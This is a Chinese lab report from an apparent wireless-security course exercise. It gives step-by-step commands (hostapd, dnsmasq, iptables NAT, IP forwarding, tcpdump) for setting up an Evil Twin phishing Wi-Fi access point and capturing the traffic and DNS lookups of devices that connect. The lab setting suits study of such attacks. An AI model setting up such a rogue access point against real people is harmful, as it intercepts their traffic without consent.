# ⽆线接⼊⽹⼊侵与防御

## 实验目标
- SSID 滥⽤与 Evil SSID
- Evil Twin

## 实验环境
- 操作系统: Kali Linux
- 虚拟机软件: VirtualBox7.1.6

## 实验内容

### Evil Twin
1. 确认当前的网卡是否支持 AP 模式
    ```
    iw list
    ```
    ![alt text](img/确认网卡支持AP.png)
2. 确认可用AP模式后，安装AP配置管理⼯具：`hostapd` 和 简易DNS&DHCP服务器：`dnsmasq`
    ```
    apt-get update && apt-get install -y hostapd dnsmasq
    ```
3. 创建并编辑 `/etc/hostapd/hostapd.conf`，内容如图所示，`ssid`为设置的钓鱼wifi的名字，`wpa_passphrase`为设置的密码
    ```bash
    sudo vim /etc/hostapd/hostapd.conf
    ```
    ![alt text](img/配置hostapd文件.png)
4. 备份并编辑 `/etc/dnsmasq.conf`，内容如图所示
    ```bash
    sudo cp /etc/dnsmasq.conf /etc/dnsmasq.conf.orig
    sudo vim /etc/dnsmasq.conf
    ```
    ![alt text](img/配置dnsmasq文件.png)
5. 启动`dnsmasq`服务
    ```bash
    service dnsmasq start
    ```
    ![alt text](img/启动dnsmasq服务.png)
6. 启⽤⽆线⽹卡
    ```bash
    ifconfig wlan0 up
    ifconfig wlan0 10.10.10.1/24
    ```
    ![alt text](img/启用无线网卡.png)
7. 确认`eth0`是否为NAT网卡并配置防⽕墙将`wlan0`的流量转发到有线⽹卡
    ```bash
    iptables -t nat -F
    iptables -F
    iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
    iptables -A FORWARD -i wlan0 -o eth0 -j ACCEPT
    ```
    ![alt text](img/配置防火墙.png)
    为了让连接钓鱼wifi的设备也能正常上网，还需要配置防火墙允许从 `eth0` 到 `wlan0` 的流量
    ```bash
    iptables -A FORWARD -i eth0 -o wlan0 -j ACCEPT
    ```
8. 开启Linux内核的IPv4数据转发功能
    ```bash
    sudo bash -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'
    ```
9. 启动 `hostapd` 进入调试模式，并对`wlan0`开启抓包
    ```bash
    hostapd -d /etc/hostapd/hostapd.conf
    tcpdump -i wlan0 -w wlan0.pcap
    ```
    ![alt text](img/以调试模式成功启动.png)
10. 成功进入调试模式后，在手机上可以看到`just_a_joke`的wifi,连接成功后，随便进入几个网站即可停止抓包，查看捕获的数据包
    ![alt text](img/有设备尝试连接假wifi.png)
    可以发现有设备连接了钓鱼wifi，其流量被捕获
11. 通过以上 `hostapd+dnsmasq` 方式配置的软AP，会利用 dnsmasq 的 `log-queries` 指令自动将所有通过 wlan0 的 DNS 查询和响应结果记录到 `log-facility` 指令定义的日志文件中
    ```bash
    #查看监控日志
    sudo cat /var/log
    ```
    通过直接查看日志来监控连接到钓鱼wifi的设备访问了哪些内容

## 遇到的问题及解决方案
- 执行`echo 1 > /proc/sys/net/ipv4/ip_forward`命令时，出现报错`zsh: permission denied: /proc/sys/net/ipv4/ip_forward`,前面加入sudo后依然无法解决:
    使用`sudo bash -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'`命令即可解决